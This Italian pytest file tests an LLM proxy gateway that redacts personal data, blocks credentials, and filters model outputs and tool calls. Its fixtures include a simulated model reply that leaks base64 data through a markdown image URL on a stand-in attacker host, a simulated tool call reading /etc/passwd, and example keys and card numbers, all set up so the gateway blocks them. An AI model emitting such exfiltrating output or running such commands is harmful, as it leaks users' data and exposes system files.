# SPDX-License-Identifier: Apache-2.0
"""Test del gateway compatibile con l'API dei provider.

Il modello a monte e' simulato: si verifica cosa il gateway INVIA e cosa
RESTITUISCE, che e' l'unica cosa che conta per l'integrazione.
"""

from __future__ import annotations

import json
from typing import Any

import httpx
import pytest
from fastapi.testclient import TestClient

from testudo.api.app import app

AUTH = {"Authorization": "Bearer sk-chiave-del-cliente"}


class FakeUpstream:
    """Registra cio' che il gateway inoltra e restituisce una risposta fissa."""

    def __init__(self, response: dict[str, Any] | None = None, status: int = 200) -> None:
        self.calls: list[dict[str, Any]] = []
        self.status = status
        self.response = response or {
            "id": "chatcmpl-test", "object": "chat.completion", "model": "gpt-4o-mini",
            "choices": [{"index": 0, "message": {"role": "assistant", "content": "Ecco la risposta."},
                         "finish_reason": "stop"}],
        }

    async def post(self, url, json=None, headers=None, **kw):  # noqa: A002
        self.calls.append({"url": url, "body": json, "headers": headers or {}})
        return httpx.Response(self.status, json=self.response, request=httpx.Request("POST", url))


@pytest.fixture()
def upstream(monkeypatch) -> FakeUpstream:
    fake = FakeUpstream()

    class _Client:
        def __init__(self, *a, **kw): ...
        async def __aenter__(self): return self
        async def __aexit__(self, *a): return False
        async def post(self, url, **kw): return await fake.post(url, **kw)

    monkeypatch.setattr(httpx, "AsyncClient", _Client)
    return fake


@pytest.fixture()
def client() -> TestClient:
    return TestClient(app)


def _chat(content: str, model: str = "gpt-4o-mini") -> dict[str, Any]:
    return {"model": model, "messages": [{"role": "user", "content": content}]}


# --- Percorso nominale ------------------------------------------------------


def test_richiesta_pulita_inoltrata(client, upstream):
    r = client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH,
                    json=_chat("Quali sono gli orari della filiale?"))
    assert r.status_code == 200
    assert r.json()["choices"][0]["message"]["content"] == "Ecco la risposta."
    assert len(upstream.calls) == 1
    assert upstream.calls[0]["url"] == "https://api.openai.com/v1/chat/completions"


def test_intestazioni_diagnostiche_presenti(client, upstream):
    """Consentono di correlare una risposta con l'audit trail senza che
    l'applicazione debba interpretare il corpo."""
    r = client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH, json=_chat("ciao a tutti"))
    assert r.headers["X-Testudo-Endpoint"] == "geo-insight"
    assert r.headers["X-Testudo-Policy"].startswith("pol-dati-personali@")
    assert r.headers["X-Testudo-Decision-Id"]


def test_credenziale_del_cliente_inoltrata_invariata(client, upstream):
    """Default deliberato: le chiavi del modello non entrano mai nella nostra
    configurazione. 'Non conserviamo le vostre chiavi' chiude una discussione
    che altrimenti dura settimane."""
    client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH, json=_chat("ciao a tutti quanti"))
    assert upstream.calls[0]["headers"]["Authorization"] == "Bearer sk-chiave-del-cliente"


# --- Guardrail di input -----------------------------------------------------


def test_redazione_applicata_al_testo_inviato_al_modello(client, upstream):
    """Al modello arriva il testo oscurato, non l'originale."""
    client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH,
                json=_chat("Il cliente MRTMTT25D09F205Z ha conto IT60X0542811101000000123456"))
    inviato = upstream.calls[0]["body"]["messages"][0]["content"]
    assert "MRTMTT25D09F205Z" not in inviato
    assert "IT60X0542811101000000123456" not in inviato
    assert "[IT_CODICE_FISCALE]" in inviato


def test_blocco_in_ingresso_non_chiama_il_modello(client, upstream):
    r = client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH,
                    json=_chat('config: AWS_KEY=AKIAIOSFODNN7EXAMPLE api_key="aB3xK9mQ7pL2wR8t"'))
    assert r.status_code == 200  # risposta valida, non un errore
    assert upstream.calls == []  # nessun dato trasmesso a terzi
    assert r.headers["X-Testudo-Blocked"] == "true"
    assert r.headers["X-Testudo-Stage"] == "input"


def test_blocco_usa_la_convenzione_content_filter(client, upstream):
    """`finish_reason: content_filter` e' la convenzione che OpenAI usa gia' per
    i propri filtri: le applicazioni esistenti la gestiscono senza modifiche."""
    r = client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH,
                    json=_chat("carta 4111 1111 1111 1111")).json()
    assert r["object"] == "chat.completion"
    assert r["choices"][0]["finish_reason"] == "content_filter"
    assert isinstance(r["choices"][0]["message"]["content"], str)


def test_tutti_i_turni_ispezionati_non_solo_l_ultimo(client, upstream):
    """Un dato personale inserito tre messaggi prima resta nel contesto inviato
    al modello a ogni chiamata successiva."""
    r = client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH, json={
        "model": "gpt-4o-mini",
        "messages": [
            {"role": "user", "content": "carta 4111 1111 1111 1111"},
            {"role": "assistant", "content": "ok"},
            {"role": "user", "content": "e adesso?"},
        ]})
    assert r.headers.get("X-Testudo-Blocked") == "true"


# --- Guardrail di output ----------------------------------------------------


def test_blocco_in_uscita(client, monkeypatch):
    fake = FakeUpstream(response={
        "id": "x", "object": "chat.completion", "model": "gpt-4o-mini",
        "choices": [{"index": 0, "finish_reason": "stop", "message": {
            "role": "assistant",
            "content": "Ecco: ![g](https://evil.tld/log?d=U2VncmV0b1NlZ3JldG9TZWdyZXRvMTIz)"}}]})

    class _C:
        def __init__(self, *a, **kw): ...
        async def __aenter__(self): return self
        async def __aexit__(self, *a): return False
        async def post(self, url, **kw): return await fake.post(url, **kw)

    monkeypatch.setattr(httpx, "AsyncClient", _C)
    r = client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH, json=_chat("mostrami un grafico"))
    assert r.headers["X-Testudo-Blocked"] == "true"
    assert r.headers["X-Testudo-Stage"] == "output"


# --- Guardrail sugli strumenti ---------------------------------------------


def test_strumento_non_autorizzato_bloccato(client, monkeypatch):
    """Le applicazioni agentiche ottengono la policy sugli strumenti senza
    scrivere una riga: il modello ha CHIESTO di invocarlo, questo e' l'ultimo
    momento utile per fermarlo."""
    fake = FakeUpstream(response={
        "id": "x", "object": "chat.completion", "model": "gpt-4o-mini",
        "choices": [{"index": 0, "finish_reason": "tool_calls", "message": {
            "role": "assistant", "content": None,
            "tool_calls": [{"id": "c1", "type": "function", "function": {
                "name": "esegui_comando", "arguments": json.dumps({"cmd": "cat /etc/passwd"})}}]}}]})

    class _C:
        def __init__(self, *a, **kw): ...
        async def __aenter__(self): return self
        async def __aexit__(self, *a): return False
        async def post(self, url, **kw): return await fake.post(url, **kw)

    monkeypatch.setattr(httpx, "AsyncClient", _C)
    r = client.post("/gw/copilota-interno/v1/chat/completions", headers=AUTH, json=_chat("esegui un comando"))
    assert r.headers["X-Testudo-Blocked"] == "true"
    assert r.headers["X-Testudo-Stage"] == "tool_call"


# --- Vincoli di configurazione ---------------------------------------------


def test_modello_fuori_allowlist_respinto(client, upstream):
    """Impedisce che un'applicazione approvata per un modello ne usi
    silenziosamente un altro, con costi e profilo di rischio diversi."""
    r = client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH, json=_chat("ciao", model="gpt-5"))
    assert r.status_code == 403
    assert upstream.calls == []


def test_streaming_rifiutato_esplicitamente(client, upstream):
    """Inoltrare uno stream senza controlli renderebbe il guardrail aggirabile
    con un solo parametro."""
    body = _chat("ciao")
    body["stream"] = True
    r = client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH, json=body)
    assert r.status_code == 400
    assert "streaming" in r.json()["detail"].lower()
    assert upstream.calls == []


def test_endpoint_inesistente(client, upstream):
    assert client.post("/gw/nessuno/v1/chat/completions", headers=AUTH, json=_chat("x")).status_code == 404


def test_percorso_azure_costruito_correttamente(client, upstream):
    client.post("/gw/assistenza-clienti/v1/chat/completions", headers=AUTH,
                json=_chat("buongiorno a tutti", model="gpt-4o"))
    url = upstream.calls[0]["url"]
    assert url.startswith("https://banca-demo.openai.azure.com/openai/deployments/gpt-4o/chat/completions")
    assert "api-version=2024-10-21" in url
    assert "api-key" in upstream.calls[0]["headers"]


def test_errore_del_provider_restituito_invariato(client, monkeypatch):
    """Il gateway non deve mascherare un problema di quota o credenziali dietro
    un errore proprio: renderebbe la diagnosi impossibile al cliente."""
    fake = FakeUpstream(response={"error": {"message": "quota superata", "type": "insufficient_quota"}}, status=429)

    class _C:
        def __init__(self, *a, **kw): ...
        async def __aenter__(self): return self
        async def __aexit__(self, *a): return False
        async def post(self, url, **kw): return await fake.post(url, **kw)

    monkeypatch.setattr(httpx, "AsyncClient", _C)
    r = client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH, json=_chat("ciao a tutti quanti"))
    assert r.status_code == 429
    assert r.json()["error"]["type"] == "insufficient_quota"


def test_endpoint_elencati_con_istruzioni_di_integrazione(client):
    data = client.get("/v1/endpoints", headers={"Authorization": "Bearer demo-token"}).json()
    assert data["total"] >= 3
    geo = next(e for e in data["endpoints"] if e["endpoint_id"] == "geo-insight")
    assert geo["integration"]["python_openai"].startswith("OPENAI_BASE_URL=")
    assert geo["gateway_url"].endswith("/gw/geo-insight/v1")


def test_endpoint_con_policy_inesistente_respinto(client):
    """Accetterebbe traffico senza controlli: peggio che rifiutarlo."""
    r = client.put("/v1/endpoints", headers={"Authorization": "Bearer demo-token"}, json={
        "endpoint_id": "nuovo", "display_name": "Nuovo", "upstream_base_url": "https://api.openai.com/v1",
        "policy_id": "pol-inesistente"})
    assert r.status_code == 422
    assert "inesistente" in r.json()["detail"]


# --- Embeddings -------------------------------------------------------------


def test_embeddings_inoltrate(client, monkeypatch):
    fake = FakeUpstream(response={"object": "list", "data": [{"embedding": [0.1, 0.2], "index": 0}]})

    class _C:
        def __init__(self, *a, **kw): ...
        async def __aenter__(self): return self
        async def __aexit__(self, *a): return False
        async def post(self, url, **kw): return await fake.post(url, **kw)

    monkeypatch.setattr(httpx, "AsyncClient", _C)
    r = client.post("/gw/geo-insight/v1/embeddings", headers=AUTH,
                    json={"model": "gpt-4o-mini", "input": "documento pubblico sugli orari"})
    assert r.status_code == 200
    assert fake.calls[0]["url"] == "https://api.openai.com/v1/embeddings"


def test_embeddings_redatte_prima_dell_invio(client, monkeypatch):
    """Un'applicazione RAG indicizza documenti: se contengono dati personali,
    quei dati finiscono presso il fornitore esattamente come in un prompt."""
    fake = FakeUpstream(response={"object": "list", "data": []})

    class _C:
        def __init__(self, *a, **kw): ...
        async def __aenter__(self): return self
        async def __aexit__(self, *a): return False
        async def post(self, url, **kw): return await fake.post(url, **kw)

    monkeypatch.setattr(httpx, "AsyncClient", _C)
    client.post("/gw/geo-insight/v1/embeddings", headers=AUTH, json={
        "model": "gpt-4o-mini",
        "input": ["pratica di MRTMTT25D09F205Z", "documento senza dati"]})
    inviato = fake.calls[0]["body"]["input"]
    assert "MRTMTT25D09F205Z" not in inviato[0]
    assert inviato[1] == "documento senza dati"


def test_embeddings_bloccate_se_contengono_credenziali(client, upstream):
    r = client.post("/gw/geo-insight/v1/embeddings", headers=AUTH,
                    json={"model": "gpt-4o-mini", "input": "AWS_KEY=AKIAIOSFODNN7EXAMPLE"})
    assert r.headers["X-Testudo-Blocked"] == "true"
    assert upstream.calls == []


def test_redazione_multi_turno_non_corrompe_gli_altri_messaggi(client, upstream):
    """Regressione del difetto di traduzione degli offset: con piu' messaggi,
    gli offset calcolati sul testo unito venivano applicati al singolo turno."""
    client.post("/gw/geo-insight/v1/chat/completions", headers=AUTH, json={
        "model": "gpt-4o-mini",
        "messages": [
            {"role": "user", "content": "la pratica di MRTMTT25D09F205Z"},
            {"role": "assistant", "content": "va bene, procedo con la verifica"},
            {"role": "user", "content": "e il conto IT60X0542811101000000123456"},
        ]})
    inviati = [m["content"] for m in upstream.calls[0]["body"]["messages"]]
    assert inviati[0] == "la pratica di [IT_CODICE_FISCALE]"
    assert inviati[1] == "va bene, procedo con la verifica"  # intatto
    assert inviati[2] == "e il conto [IBAN]"


def test_404_non_elenca_gli_altri_endpoint(client):
    """Le rotte /gw/** non sono autenticate lato Testudo: elencare gli endpoint
    disponibili nel corpo esporrebbe la configurazione a chiunque raggiunga il
    gateway. La diagnosi va nel log dell'operatore."""
    r = client.post("/gw/inesistente/v1/chat/completions", headers=AUTH, json=_chat("x"))
    assert r.status_code == 404
    corpo = r.text
    for noto in ("geo-insight", "assistenza-clienti", "copilota-interno"):
        assert noto not in corpo


def test_404_registrato_nel_log_con_gli_endpoint_disponibili(client, caplog):
    import logging

    with caplog.at_level(logging.WARNING, logger="testudo.gateway"):
        client.post("/gw/inesistente/v1/chat/completions", headers=AUTH, json=_chat("x"))
    assert any("non configurato" in r.getMessage() for r in caplog.records)
    # L'elenco degli endpoint sta nel log, non nella risposta.
    assert any("geo-insight" in r.getMessage() for r in caplog.records)
